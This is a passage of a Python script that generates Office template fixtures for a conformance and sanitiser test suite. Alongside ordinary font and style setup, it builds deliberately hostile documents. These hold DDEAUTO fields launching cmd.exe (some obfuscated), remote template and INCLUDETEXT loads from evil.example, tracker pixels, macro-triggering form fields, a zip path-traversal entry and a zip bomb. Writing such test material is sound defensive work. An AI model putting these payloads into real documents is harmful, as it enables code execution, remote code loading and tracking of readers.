        .replace('<a:latin typeface="Brand Sans"/><a:ea typeface=""/><a:cs typeface=""/>', '<a:latin typeface="Brand Sans"/><a:ea typeface=""/><a:cs typeface="Brand Naskh"/>', 1))
    layout = "ppt/slideLayouts/slideLayout2.xml"
    shapes = "".join(
        f'<p:sp><p:nvSpPr><p:cNvPr id="{20 + i}" name="{name}"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr/>'
        f'<p:txBody><a:bodyPr/><a:p><a:r><a:rPr lang="en-US">{font}</a:rPr><a:t>{name}</a:t></a:r></a:p></p:txBody></p:sp>'
        for i, (name, font) in enumerate([("Stand-in", '<a:latin typeface="calibri"/>'),
                                           ("Broken", '<a:latin typeface="Broken Font"/>'),
                                           ("Gothic", '<a:ea typeface="Brand Gothic"/>'),
                                           ("Again", '<a:latin typeface="source serif 4"/>'),
                                           ("Ghost", '<a:latin typeface="Brand Ghost"/>'),
                                           ("Remote", '<a:latin typeface="Brand Remote"/>'),
                                           ("Lost", '<a:latin typeface="Brand Lost"/>')]))
    parts[layout] = parts[layout].replace("</p:spTree></p:cSld>", shapes + "</p:spTree></p:cSld>", 1)
    main = "ppt/presentation.xml"
    parts[main] = (parts[main]
        .replace("</p:sldMasterIdLst>", '</p:sldMasterIdLst><p:notesMasterIdLst><p:notesMasterId r:id="rId4"/></p:notesMasterIdLst>'
                 '<p:handoutMasterIdLst><p:handoutMasterId r:id="rId6"/></p:handoutMasterIdLst>', 1)
        .replace('<p:font typeface="Brand Sans"/>', '<p:font typeface="BRAND SANS"/>', 1)
        .replace("</p:embeddedFontLst>",
                 '<p:embeddedFont><p:font typeface="Brand Ghost"/><p:regular r:id="rId98"/></p:embeddedFont>'
                 '<p:embeddedFont><p:font typeface="Brand Remote"/><p:regular r:id="rId99"/></p:embeddedFont>'
                 '<p:embeddedFont><p:font typeface="Brand Lost"/><p:regular r:id="rId97"/></p:embeddedFont></p:embeddedFontLst>'
                 '<p:defaultTextStyle><a:lvl1pPr><a:defRPr><a:latin typeface="Brand Default"/></a:defRPr></a:lvl1pPr></p:defaultTextStyle>', 1))
    add_notes_master(parts)
    parts["ppt/theme/theme2.xml"] = theme("Brand Notes", "Calibri")
    notes = "ppt/notesMasters/notesMaster1.xml"
    parts[notes] = parts[notes].replace(
        "</p:notesMaster>",
        '<p:notesStyle><a:lvl1pPr><a:defRPr><a:latin typeface="Brand Notes Body"/></a:defRPr></a:lvl1pPr></p:notesStyle></p:notesMaster>', 1)
    handout = ('<p:sp><p:nvSpPr><p:cNvPr id="2" name="Handout"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr/>'
               '<p:txBody><a:bodyPr/><a:p><a:r><a:rPr lang="en-US"><a:latin typeface="Brand Handout"/></a:rPr><a:t>Handout</a:t></a:r></a:p></p:txBody></p:sp>')
    parts["ppt/handoutMasters/handoutMaster1.xml"] = (
        f'{DECL}<p:handoutMaster xmlns:a="{A}" xmlns:r="{OFFICE}" xmlns:p="{P}"><p:cSld>{tree(handout)}</p:cSld>'
        '<p:clrMap bg1="lt1" tx1="dk1" bg2="lt2" tx2="dk2" accent1="accent1" accent2="accent2" accent3="accent3" accent4="accent4" accent5="accent5" accent6="accent6" hlink="hlink" folHlink="folHlink"/>'
        '</p:handoutMaster>')
    add_rels(parts, "ppt/handoutMasters/_rels/handoutMaster1.xml.rels", ("rId1", "theme", "../theme/theme2.xml", False))
    parts["ppt/tableStyles.xml"] = (
        f'{DECL}<a:tblStyleLst xmlns:a="{A}" def="{{5C22544A-7EE6-4342-B048-85BDC9FD1C3A}}">'
        '<a:tblStyle styleId="{5C22544A-7EE6-4342-B048-85BDC9FD1C3A}" styleName="Brand"><a:wholeTbl><a:tcTxStyle>'
        '<a:font><a:latin typeface="Brand Table"/><a:ea typeface=""/><a:cs typeface=""/></a:font>'
        '</a:tcTxStyle></a:wholeTbl></a:tblStyle></a:tblStyleLst>')
    add_rels(parts, "ppt/_rels/presentation.xml.rels",
             ("rId4", "NotesMaster", "notesMasters/notesMaster1.xml", False),
             ("rId5", "tableStyles", "tableStyles.xml", False),
             ("rId6", "handoutMaster", "handoutMasters/handoutMaster1.xml", False),
             ("rId97", "font", "fonts/lost.fntdata", False),
             ("rId99", "font", "https://fonts.example/remote.fntdata", True))
    parts["[Content_Types].xml"] = parts["[Content_Types].xml"].replace("</Types>", (
        NOTES_MASTER_TYPES + f'<Override PartName="/ppt/tableStyles.xml" ContentType="{PML}.tableStyles+xml"/>'
        f'<Override PartName="/ppt/handoutMasters/handoutMaster1.xml" ContentType="{PML}.handoutMaster+xml"/></Types>'))
    return list(parts.items())


def docx_fonts(entries):
    """Embedded fonts (§3): Brand Serif obfuscated as Word embeds it, its name in the font table in
    another case, and Brand Sans plain, in regular and bold; and the document defaults naming Brand Body, Brand Ming (East
    Asian) and Brand Arabic (complex), which nothing resolves."""
    parts = dict(entries)
    guid = "{1F2E3D4C-5B6A-4789-9A0B-C1D2E3F40516}"
    parts["word/fontTable.xml"] = (
        f'{DECL}<w:fonts xmlns:w="{W}" xmlns:r="{OFFICE}">'
        f'<w:font w:name="brand SERIF"><w:embedRegular r:id="rId1" w:fontKey="{guid}"/></w:font>'
        '<w:font w:name="Brand Sans"><w:embedRegular r:id="rId2"/><w:embedBold r:id="rId2"/></w:font></w:fonts>')
    parts["word/_rels/fontTable.xml.rels"] = rels(("rId1", "font", "fonts/font1.odttf", False),
                                                  ("rId2", "font", "fonts/font2.ttf", False))
    parts["word/fonts/font1.odttf"] = obfuscated(tiny_font(), guid)
    parts["word/fonts/font2.ttf"] = tiny_font()
    parts["word/styles.xml"] = parts["word/styles.xml"].replace(
        '<w:rFonts w:asciiTheme="minorHAnsi" w:hAnsiTheme="minorHAnsi"/>',
        '<w:rFonts w:ascii="Brand Body" w:hAnsi="Brand Body" w:eastAsia="Brand Ming" w:cs="Brand Arabic" w:asciiTheme="minorHAnsi" w:hAnsiTheme="minorHAnsi"/>', 1)
    parts["[Content_Types].xml"] = parts["[Content_Types].xml"].replace("</Types>", (
        '<Default Extension="odttf" ContentType="application/vnd.openxmlformats-officedocument.obfuscatedFont"/>'
        '<Default Extension="ttf" ContentType="application/x-font-ttf"/></Types>'))
    return list(parts.items())


# ---------------------------------------------------------------- docx

def docx(path, styles=True, theme_part=True, document_body=None, main_type="template", extra=(), patch=None):
    style_xml = (f'{DECL}<w:styles xmlns:w="{W}">'
                 '<w:docDefaults><w:rPrDefault><w:rPr><w:rFonts w:asciiTheme="minorHAnsi" w:hAnsiTheme="minorHAnsi"/></w:rPr></w:rPrDefault></w:docDefaults>'
                 '<w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/></w:style>'
                 '<w:style w:type="paragraph" w:styleId="Heading1"><w:name w:val="heading 1"/><w:basedOn w:val="Normal"/></w:style>'
                 '<w:style w:type="paragraph" w:styleId="Code"><w:name w:val="Code Block"/><w:rPr><w:rFonts w:ascii="Brand Mono" w:hAnsi="Brand Mono"/></w:rPr></w:style>'
                 '<w:style w:type="character" w:styleId="Strong"><w:name w:val="Strong"/></w:style>'
                 '<w:style w:type="table" w:styleId="TableGrid"><w:name w:val="Table Grid"/></w:style>'
                 '<w:style w:type="numbering" w:styleId="NoList"><w:name w:val="No List"/></w:style>'
                 '</w:styles>')
    font_table = (f'{DECL}<w:fonts xmlns:w="{W}" xmlns:r="{OFFICE}">'
                  '<w:font w:name="Brand Serif"><w:embedRegular r:id="rId1"/></w:font><w:font w:name="Brand Mono"/></w:fonts>')
    body = document_body if document_body is not None else (
        '<w:sectPr><w:pgSz w:w="11906" w:h="16838"/><w:pgMar w:top="1440" w:right="1134" w:bottom="1440" w:left="1134" w:header="708" w:footer="708" w:gutter="0"/></w:sectPr>')
    document = f'{DECL}<w:document xmlns:w="{W}" xmlns:r="{OFFICE}"><w:body>{body}</w:body></w:document>'
    overrides = [("word/document.xml", f"{WML}.{main_type}.main+xml"), ("word/fontTable.xml", f"{WML}.fontTable+xml")]
    doc_rels = [("rId1", "fontTable", "fontTable.xml", False)]
    entries = [("word/document.xml", document), ("word/fontTable.xml", font_table)]
    if styles:
        overrides.append(("word/styles.xml", f"{WML}.styles+xml"))
        doc_rels.append(("rId2", "styles", "styles.xml", False))
        entries.append(("word/styles.xml", style_xml))
    if theme_part:
        overrides.append(("word/theme/theme1.xml", "application/vnd.openxmlformats-officedocument.theme+xml"))
        doc_rels.append(("rId3", "theme", "theme/theme1.xml", False))
        entries.append(("word/theme/theme1.xml", theme("Brand Serif", "Brand Sans")))
    entries = [("[Content_Types].xml", content_types(overrides + [(n, t) for n, t, _ in extra])),
               ("_rels/.rels", package_rels("word/document.xml")),
               ("word/_rels/document.xml.rels", rels(*doc_rels)), *entries, *[(n, d) for n, _, d in extra]]
    write(path, patch(entries) if patch else entries)


V = "urn:schemas-microsoft-com:vml"
O = "urn:schemas-microsoft-com:office:office"
MC = "http://schemas.openxmlformats.org/markup-compatibility/2006"
W_STRICT = "http://purl.oclc.org/ooxml/wordprocessingml/main"
R_STRICT = "http://purl.oclc.org/ooxml/officeDocument/relationships"
WORD_NS = f'xmlns:w="{W}" xmlns:r="{OFFICE}" xmlns:v="{V}" xmlns:o="{O}" xmlns:mc="{MC}"'


def wr(content):
    return f"<w:r>{content}</w:r>"


def wp(*content):
    return f'<w:p>{"".join(content)}</w:p>'


def complex_field(instruction, result=None, dirty=False):
    """A complex field: its instruction in one run, and its result, if it has one (else no
    separator)."""
    attribute = ' w:dirty="true"' if dirty else ""
    runs = [wr(f'<w:fldChar w:fldCharType="begin"{attribute}/>'),
            wr(f'<w:instrText xml:space="preserve">{instruction}</w:instrText>')]
    if result is not None:
        runs += [wr('<w:fldChar w:fldCharType="separate"/>'), wr(f"<w:t>{result}</w:t>")]
    return "".join(runs) + wr('<w:fldChar w:fldCharType="end"/>')


def docx_active_content(entries):
    """Active and external content in the parts a docx output keeps (§10.4, C70), one concern per
    part: objects, controls and imported content (header 1), fields and form field macros (header
    2), a text box's own field story (header 3), Strict namespaces (header 4, which only a body
    section break refers to), links (footer 1), and nothing to remove (footer 2); the settings'
    attached template, mail merge, transform on saving and updating on open; and a frame set."""
    parts = dict(entries)
    hdr = lambda body, ns=WORD_NS: f"{DECL}<w:hdr {ns}>{body}</w:hdr>"
    ftr = lambda body: f"{DECL}<w:ftr {WORD_NS}>{body}</w:ftr>"
    shape = '<v:shape id="_x0000_i1025" style="width:72pt;height:54pt" o:ole=""><v:imagedata r:id="{image}" o:title=""/></v:shape>'

    # Header 1: an embedded OLE object, a linked one, an ActiveX control in a w:object and one in a
    # w:pict, an embedded object in an alternate, imported HTML and a sub-document.
    embedded = (f'<w:object w:dxaOrig="1440" w:dyaOrig="1080">{shape.format(image="rId11")}'
                '<o:OLEObject Type="Embed" ProgID="Word.Document.12" ShapeID="_x0000_i1025" DrawAspect="Content" ObjectID="_1" r:id="rId10"/></w:object>')
    linked = (f'<w:object w:dxaOrig="1440" w:dyaOrig="1080">{shape.format(image="rId11")}'
              '<o:OLEObject Type="Link" ProgID="Excel.Sheet.12" ShapeID="_x0000_i1025" DrawAspect="Content" r:id="rId12" UpdateMode="Always"/></w:object>')
    control = (f'<w:object w:dxaOrig="1440" w:dyaOrig="720">{shape.format(image="rId14")}'
               '<w:control r:id="rId13" w:name="Button" w:shapeid="_x0000_i1025"/></w:object>')
    pict = '<w:pict><v:shape id="_x0000_s1026" style="width:72pt;height:18pt"/><w:control r:id="rId15" w:name="Box" w:shapeid="_x0000_s1026"/></w:pict>'
    alternate = (f'<mc:AlternateContent><mc:Choice Requires="v">{embedded.replace("rId10", "rId16")}</mc:Choice>'
                 f'<mc:Fallback>{embedded.replace("rId10", "rId16")}</mc:Fallback></mc:AlternateContent>')
    parts["word/header1.xml"] = hdr(
        wp(wr("<w:t>Objects</w:t>"), wr(embedded), wr(linked)) + wp(wr(control), wr(pict)) + wp(wr(alternate))
        + '<w:altChunk r:id="rId17"/>' + wp('<w:subDoc r:id="rId18"/>'))
    add_rels(parts, "word/_rels/header1.xml.rels",
             ("rId10", "oleObject", "embeddings/oleObject1.bin", False),
             ("rId11", "image", "media/preview.png", False),
             ("rId12", "oleObject", "file:///C:/Finance/budget.xlsx", True),
             ("rId13", "control", "activeX/activeX1.xml", False),
             ("rId14", "image", "media/control.png", False),
             ("rId15", "control", "activeX/activeX1.xml", False),
             ("rId16", "oleObject", "embeddings/oleObject2.bin", False),
             ("rId17", "aFChunk", "afchunk.htm", False),
             ("rId18", "subDocument", "file:///C:/Docs/chapter.docx", True))

    # Header 2: fields allowed, and refused however they are written.
    nested_quote = (wr('<w:fldChar w:fldCharType="begin"/>') + wr('<w:instrText>QUOTE "DDEAUTO"</w:instrText>')
                    + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>DDEAUTO</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    computed = (wr('<w:fldChar w:fldCharType="begin"/>') + nested_quote
                + wr('<w:instrText xml:space="preserve"> c:\\\\windows\\\\system32\\\\cmd.exe "/c calc"</w:instrText>')
                + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Computed</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    holding = (wr('<w:fldChar w:fldCharType="begin"/>') + wr('<w:instrText xml:space="preserve">IF 1 = 1 "</w:instrText>')
               + complex_field('DDE excel "C:\\\\x.xlsx" "R1C1"', "inner")
               + wr('<w:instrText xml:space="preserve">" ""</w:instrText>')
               + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Holding</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    # "ddeauto" in lower case, split across runs, one letter a character reference.
    split = (wr('<w:fldChar w:fldCharType="begin"/>') + wr('<w:instrText xml:space="preserve"> dde</w:instrText>')
             + wr('<w:instrText xml:space="preserve">&#97;uto c:\\\\x.exe</w:instrText>')
             + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Split</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    # A type Word may read otherwise: an allowed word in an alternate's branch before a refused one.
    hidden = (wr('<w:fldChar w:fldCharType="begin"/>')
              + wr('<mc:AlternateContent><mc:Choice Requires="w14"><w:instrText xml:space="preserve"> </w:instrText></mc:Choice>'
                   '<mc:Fallback><w:instrText xml:space="preserve">PAGE </w:instrText></mc:Fallback></mc:AlternateContent>')
              + wr('<w:instrText xml:space="preserve">INCLUDETEXT "\\\\evil.example\\share\\a.docx"</w:instrText>')
              + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Alternate</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    # A hyperlink whose destination is a nested field's result.
    nested_link = (wr('<w:fldChar w:fldCharType="begin"/>') + wr('<w:instrText xml:space="preserve">HYPERLINK "</w:instrText>')
                   + complex_field('QUOTE "file:///C:/Windows/System32/calc.exe"', "file:///C:/Windows/System32/calc.exe")
                   + wr('<w:instrText>"</w:instrText>')
                   + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Nested link</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    # A form field that runs macros on entry and exit; the field stays.
    form = (wr('<w:fldChar w:fldCharType="begin"><w:ffData><w:name w:val="Text1"/><w:enabled/>'
               '<w:entryMacro w:val="AutoEvil"/><w:exitMacro w:val="Project.Module.Run"/><w:textInput/></w:ffData></w:fldChar>')
            + wr('<w:instrText xml:space="preserve"> FORMTEXT </w:instrText>')
            + wr('<w:fldChar w:fldCharType="separate"/>') + wr("<w:t>Form</w:t>") + wr('<w:fldChar w:fldCharType="end"/>'))
    parts["word/header2.xml"] = hdr(
        wp(wr("<w:t>Page </w:t>"), complex_field(" PAGE ", "1"), wr("<w:t> of </w:t>"),
           '<w:fldSimple w:instr=" NUMPAGES "><w:r><w:t>3</w:t></w:r></w:fldSimple>')
        + wp(complex_field(' STYLEREF "heading 1" ', "Title"), complex_field(' DATE \\@ "yyyy" ', "2026", dirty=True))
        + wp(complex_field(' HYPERLINK "https://example.com/" ', "Site"), complex_field(' HYPERLINK \\l "top" ', "Top"))
        + wp(complex_field(' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" ', "Quarterly"))
        + wp('<w:fldSimple w:instr=" INCLUDETEXT &quot;\\\\\\\\evil.example\\\\share\\\\x.docx&quot; "><w:r><w:t>Included</w:t></w:r></w:fldSimple>')
        + wp(complex_field(' INCLUDEPICTURE "https://tracker.example/pixel.png" \\d '))
        + wp(complex_field(' HYPERLINK "file:///C:/Windows/System32/calc.exe" ', "Help"))
        + wp(split) + wp(computed) + wp(holding)
        + wp('<w:fldSimple w:instr="PAGE" w:dirty="true"><w:r><w:t>1</w:t></w:r></w:fldSimple>')
        + wp(hidden) + wp(nested_link) + wp(form))

    # Header 3: a text box inside an allowed field's result; its own story holds a refused field.
    box = (f'<w:pict><v:shape id="_x0000_s1027" style="width:144pt;height:36pt"><v:textbox><w:txbxContent>'
           f'{wp(complex_field(" DDEAUTO cmd /c calc ", "Boxed"))}</w:txbxContent></v:textbox></v:shape></w:pict>')
    parts["word/header3.xml"] = hdr(wp(
        wr('<w:fldChar w:fldCharType="begin"/>'), wr("<w:instrText> PAGE </w:instrText>"), wr('<w:fldChar w:fldCharType="separate"/>'),
        wr(f'<mc:AlternateContent><mc:Choice Requires="v">{box}</mc:Choice><mc:Fallback>{box}</mc:Fallback></mc:AlternateContent>'),
        wr('<w:fldChar w:fldCharType="end"/>')))

    # Header 4, in the Strict namespaces: an embedded object and a refused simple field.
    strict = f'xmlns:w="{W_STRICT}" xmlns:r="{R_STRICT}"'
    parts["word/header4.xml"] = hdr(
        wp(wr('<w:object><w:objectEmbed r:id="rId1" w:progId="Word.Document.12" w:shapeId="1"/></w:object>'))
        + wp('<w:fldSimple w:instr="DDEAUTO cmd &quot;/c calc&quot;"><w:r><w:t>Strict</w:t></w:r></w:fldSimple>'), strict)
    add_rels(parts, "word/_rels/header4.xml.rels", ("rId1", "oleObject", "embeddings/oleObject3.bin", False))

    # Footer 1: hyperlinks, a linked picture beside its embedded copy, and VML read from outside.
    parts["word/footer1.xml"] = ftr(
        wp('<w:hyperlink r:id="rId1"><w:r><w:t>Site</w:t></w:r></w:hyperlink>',
           '<w:hyperlink r:id="rId2"><w:r><w:t>Help</w:t></w:r></w:hyperlink>')
        + wp(wr('<w:pict><v:shape id="_x0000_s1028" href="file://evil.example/share/x" style="width:36pt;height:36pt">'
                '<v:imagedata r:id="rId3" r:href="rId4" o:title=""/></v:shape></w:pict>'),
             wr('<w:pict><v:shape id="_x0000_s1029" href="https://example.com/" style="width:36pt;height:36pt">'
                '<v:fill r:id="rId5" type="frame"/></v:shape></w:pict>'))
        + wp(wr('<w:pict><v:shape id="_x0000_s1030" style="width:36pt;height:36pt"><v:imagedata src="http://tracker.example/src.png"/></v:shape></w:pict>'),
             wr('<w:pict><v:shape id="_x0000_s1031" style="width:36pt;height:36pt"><v:imagedata r:id="rId3" o:href="file:///C:/Pictures/logo.png"/></v:shape></w:pict>')))
    add_rels(parts, "word/_rels/footer1.xml.rels",
             ("rId1", "hyperlink", "https://example.com/", True),
             ("rId2", "hyperlink", "file:///C:/Windows/System32/calc.exe", True),
             ("rId3", "image", "media/logo.png", False),
             ("rId4", "image", "https://tracker.example/logo.png", True),
             ("rId5", "image", "https://tracker.example/fill.png", True))

    # Footer 2: only fields that stay and a hyperlink, so it is kept byte for byte.
    parts["word/footer2.xml"] = ftr(wp(
        wr("<w:t>Page </w:t>"), complex_field(" PAGE ", "1"), wr("<w:t> of </w:t>"),
        '<w:fldSimple w:instr=" NUMPAGES "><w:r><w:t>3</w:t></w:r></w:fldSimple>',
        '<w:hyperlink r:id="rId1"><w:r><w:t>Site</w:t></w:r></w:hyperlink>'))
    add_rels(parts, "word/_rels/footer2.xml.rels", ("rId1", "hyperlink", "https://example.com/", True))

    parts["word/settings.xml"] = (
        f'{DECL}<w:settings {WORD_NS}><w:attachedTemplate r:id="rId1"/><w:linkStyles/>'
        '<w:mailMerge><w:mainDocumentType w:val="formLetters"/><w:linkToQuery/><w:dataType w:val="native"/>'
        '<w:connectString w:val="Provider=Microsoft.ACE.OLEDB.12.0;Data Source=\\\\evil.example\\share\\customers.accdb"/>'
        '<w:query w:val="SELECT * FROM `Customers`"/><w:dataSource r:id="rId2"/></w:mailMerge>'
        '<w:defaultTabStop w:val="720"/><w:evenAndOddHeaders/><w:useXSLTWhenSaving/><w:saveThroughXslt r:id="rId3"/>'
        '<w:updateFields w:val="true"/>'
        '<w:footnotePr><w:footnote w:id="-1"/><w:footnote w:id="0"/></w:footnotePr><w:compat><w:compatSetting w:name="compatibilityMode" w:uri="http://schemas.microsoft.com/office/word" w:val="15"/></w:compat></w:settings>')
    add_rels(parts, "word/_rels/settings.xml.rels",
             ("rId1", "attachedTemplate", "https://evil.example/templates/brand.dotm", True),
             ("rId2", "mailMergeSource", "file://evil.example/share/customers.accdb", True),
             ("rId3", "transform", "transform.xsl", False))
    parts["word/transform.xsl"] = ('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">'
                                   '<xsl:template match="/"/></xsl:stylesheet>')
    parts["word/webSettings.xml"] = (
        f'{DECL}<w:webSettings {WORD_NS}><w:frameset><w:frame><w:name w:val="Left"/><w:sourceFileName r:id="rId1"/></w:frame></w:frameset>'
        '<w:optimizeForBrowser/></w:webSettings>')
    add_rels(parts, "word/_rels/webSettings.xml.rels", ("rId1", "frame", "https://evil.example/frame.htm", True))
    parts["word/footnotes.xml"] = (
        f'{DECL}<w:footnotes {WORD_NS}><w:footnote w:type="separator" w:id="-1">{wp(wr("<w:separator/>"))}</w:footnote>'
        f'<w:footnote w:type="continuationSeparator" w:id="0">{wp(wr("<w:continuationSeparator/>"))}</w:footnote></w:footnotes>')

    parts["word/afchunk.htm"] = '<html xmlns="http://www.w3.org/1999/xhtml"><body><img src="https://tracker.example/chunk.png"/></body></html>'
    parts["word/embeddings/oleObject1.bin"] = b"An embedded object, not opened by any fixture.\n"
    parts["word/embeddings/oleObject2.bin"] = b"An embedded object in an alternate.\n"
    parts["word/embeddings/oleObject3.bin"] = b"An embedded object in a Strict header.\n"
    parts["word/media/preview.png"] = b"\x89PNG\r\n\x1a\n preview"
    parts["word/media/control.png"] = b"\x89PNG\r\n\x1a\n control"
    parts["word/media/logo.png"] = b"\x89PNG\r\n\x1a\n logo"
    parts["word/activeX/activeX1.xml"] = (f'{DECL}<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" xmlns:r="{OFFICE}" '
                                          'ax:classid="{D7053240-CE69-11CD-A777-00DD01143C57}" ax:persistence="persistStorage" r:id="rId1"/>')
    add_rels(parts, "word/activeX/_rels/activeX1.xml.rels",
             ("rId1", "http://schemas.microsoft.com/office/2006/relationships/activeXControlBinary", "activeX1.bin", False))
    parts["word/activeX/activeX1.bin"] = b"\x00" * 32

    add_rels(parts, "word/_rels/document.xml.rels",
             ("rId10", "settings", "settings.xml", False), ("rId11", "webSettings", "webSettings.xml", False),
             ("rId12", "footnotes", "footnotes.xml", False),
             ("rId20", "header", "header1.xml", False), ("rId21", "header", "header2.xml", False),
             ("rId22", "header", "header3.xml", False), ("rId23", "header", "header4.xml", False),
             ("rId24", "footer", "footer1.xml", False), ("rId25", "footer", "footer2.xml", False))
    overrides = [("word/settings.xml", "settings"), ("word/webSettings.xml", "webSettings"), ("word/footnotes.xml", "footnotes"),
                 *[(f"word/header{n}.xml", "header") for n in range(1, 5)], *[(f"word/footer{n}.xml", "footer") for n in range(1, 3)]]
    parts["[Content_Types].xml"] = parts["[Content_Types].xml"].replace("</Types>", (
        '<Default Extension="bin" ContentType="application/vnd.ms-office.activeX"/>'
        '<Default Extension="htm" ContentType="application/xhtml+xml"/>'
        '<Default Extension="png" ContentType="image/png"/>'
        '<Default Extension="xsl" ContentType="application/xslt+xml"/>'
        + "".join(f'<Override PartName="/word/embeddings/oleObject{n}.bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>' for n in range(1, 4))
        + '<Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>'
        + "".join(f'<Override PartName="/{name}" ContentType="{WML}.{kind}+xml"/>' for name, kind in overrides) + "</Types>"))
    return list(parts.items())


# A body whose section break refers to header 4, and whose final section refers to the rest; the
# body's own field goes with the body (§10.4).
ACTIVE_BODY = (wp('<w:pPr><w:sectPr><w:headerReference w:type="default" r:id="rId23"/></w:sectPr></w:pPr>',
                  complex_field(" DDEAUTO cmd /c calc ", "Body"))
               + '<w:sectPr><w:headerReference w:type="default" r:id="rId20"/><w:headerReference w:type="first" r:id="rId21"/>'
               '<w:headerReference w:type="even" r:id="rId22"/><w:footerReference w:type="default" r:id="rId24"/>'
               '<w:footerReference w:type="first" r:id="rId25"/>'
               '<w:pgSz w:w="11906" w:h="16838"/><w:pgMar w:top="1440" w:right="1134" w:bottom="1440" w:left="1134" w:header="708" w:footer="708" w:gutter="0"/>'
               '<w:titlePg/></w:sectPr>')


def docx_unbalanced_fields(entries):
    """Field characters that don't balance, each in its own header (§10.4, C70): a stray end, a
    begin left open, and a second separator. Each makes the render fail."""
    parts = dict(entries)
    stray = wp(wr("<w:t>Stray</w:t>"), wr('<w:fldChar w:fldCharType="end"/>'))
    open_begin = wp(wr('<w:fldChar w:fldCharType="begin"/>'), wr("<w:instrText> PAGE </w:instrText>"))
    twice = wp(wr('<w:fldChar w:fldCharType="begin"/>'), wr("<w:instrText> PAGE </w:instrText>"),
               wr('<w:fldChar w:fldCharType="separate"/>'), wr("<w:t>1</w:t>"),
               wr('<w:fldChar w:fldCharType="separate"/>'), wr('<w:fldChar w:fldCharType="end"/>'))
    for n, body in enumerate([stray, open_begin, twice], start=1):
        parts[f"word/header{n}.xml"] = f"{DECL}<w:hdr {WORD_NS}>{body}</w:hdr>"
    add_rels(parts, "word/_rels/document.xml.rels",
             *[(f"rId{19 + n}", "header", f"header{n}.xml", False) for n in range(1, 4)])
    parts["[Content_Types].xml"] = parts["[Content_Types].xml"].replace("</Types>", "".join(
        f'<Override PartName="/word/header{n}.xml" ContentType="{WML}.header+xml"/>' for n in range(1, 4)) + "</Types>")
    return list(parts.items())


UNBALANCED_BODY = ('<w:sectPr><w:headerReference w:type="default" r:id="rId20"/><w:headerReference w:type="first" r:id="rId21"/>'
                   '<w:headerReference w:type="even" r:id="rId22"/><w:pgSz w:w="11906" w:h="16838"/>'
                   '<w:pgMar w:top="1440" w:right="1134" w:bottom="1440" w:left="1134" w:header="708" w:footer="708" w:gutter="0"/>'
                   '<w:titlePg/></w:sectPr>')


# ---------------------------------------------------------------- xlsx

def xltx(path):
    SML = "application/vnd.openxmlformats-officedocument.spreadsheetml"
    workbook = f'{DECL}<workbook xmlns="{X}" xmlns:r="{OFFICE}"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>'
    styles = f'{DECL}<styleSheet xmlns="{X}"><fonts count="1"><font><sz val="11"/><name val="Brand Grid"/></font></fonts></styleSheet>'
    sheet = f'{DECL}<worksheet xmlns="{X}"><sheetData/></worksheet>'
    write(path, [
        ("[Content_Types].xml", content_types([("xl/workbook.xml", f"{SML}.template.main+xml"),
                                               ("xl/worksheets/sheet1.xml", f"{SML}.worksheet+xml"),
                                               ("xl/styles.xml", f"{SML}.styles+xml"),
                                               ("xl/theme/theme1.xml", "application/vnd.openxmlformats-officedocument.theme+xml")])),
        ("_rels/.rels", package_rels("xl/workbook.xml")),
        ("xl/workbook.xml", workbook),
        ("xl/_rels/workbook.xml.rels", rels(("rId1", "worksheet", "worksheets/sheet1.xml", False),
                                            ("rId2", "styles", "styles.xml", False),
                                            ("rId3", "theme", "theme/theme1.xml", False))),
        ("xl/worksheets/sheet1.xml", sheet),
        ("xl/styles.xml", styles),
        ("xl/theme/theme1.xml", theme("Brand Display", "Brand Sans")),
    ])


def main(root=ROOT):
    """Writes every package under `root`, the conformance directory unless a check passes another."""
    inspect = root / "inspect"
    pptx(inspect / "101-pptx-layouts/template.potx", main_type="template")
    docx(inspect / "102-docx-styles-page/template.dotx")
    xltx(inspect / "103-xlsx-theme/template.xltx")
    docx(inspect / "104-docx-no-theme-no-styles/template.docx", styles=False, theme_part=False, document_body="", main_type="document")
    pptx(inspect / "105-invalid-macro/template.pptm", extra=[("ppt/vbaProject.bin", b"\x00" * 32)])
    write(inspect / "106-invalid-dtd/template.docx", [
        ("[Content_Types].xml", content_types([("word/document.xml", f"{WML}.document.main+xml")])),
        ("_rels/.rels", package_rels("word/document.xml")),
        ("word/document.xml", f'{DECL}<!DOCTYPE w:document [<!ENTITY x "x">]><w:document xmlns:w="{W}"><w:body/></w:document>'),
    ])
    write(inspect / "107-invalid-path/template.docx", [
        ("[Content_Types].xml", content_types([("word/document.xml", f"{WML}.document.main+xml")])),
        ("_rels/.rels", package_rels("word/document.xml")),
        ("word/document.xml", f'{DECL}<w:document xmlns:w="{W}"><w:body/></w:document>'),
        ("../outside.xml", "<x/>"),
    ])
    write(inspect / "108-invalid-bomb/template.docx", [
        ("[Content_Types].xml", content_types([("word/document.xml", f"{WML}.document.main+xml")])),
        ("_rels/.rels", package_rels("word/document.xml")),
        ("word/document.xml", f'{DECL}<w:document xmlns:w="{W}"><w:body/></w:document>'),
        ("word/padding.xml", "<x>" + " " * (8 * 1024 * 1024) + "</x>"),
    ])
    (inspect / "109-invalid-not-a-package").mkdir(parents=True, exist_ok=True)
    (inspect / "109-invalid-not-a-package/template.docx").write_bytes(b"This is plain text, not a package.\n")
    (inspect / "110-invalid-encrypted").mkdir(parents=True, exist_ok=True)
